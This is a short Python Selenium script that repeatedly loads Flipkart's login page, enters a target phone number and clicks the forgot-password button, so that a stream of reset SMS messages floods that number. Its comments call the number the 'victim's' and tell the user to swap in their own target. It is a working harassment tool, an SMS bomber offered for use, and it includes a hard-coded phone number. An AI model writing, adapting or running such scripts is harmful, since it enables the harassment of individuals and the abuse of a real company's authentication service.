from selenium import webdriver
from selenium.webdriver.common.by import By
import time

# create instance of Chrome webdriver
browser = webdriver.Chrome()

# set the frequency of sms which is approx maximum to 10 per 24 days
frequency = 10

# target mobile number, change it to victim's number and
# also ensure that it's registered on flipkart
mobile_number ="8074004570"

for i in range(frequency):
    browser.get('https://www.flipkart.com/account/login?ret=/')

    # find the element where we have to 
    # enter the number using the class name
    number = browser.find_element(By.XPATH, "/html/body/div/div/div[3]/div/div[2]/div/form/div[1]/input")

    # automatically type the target number
    number.send_keys(mobile_number)
    
    # find the element to send a forgot password
    # request using it's class name
    button = browser.find_element(By.XPATH, "/html/body/div/div/div[3]/div/div[2]/div/form/div[3]/button")
    button.click()

    
    # set the interval to send each sms
    time.sleep(2)
    
# Close the browser
browser.quit()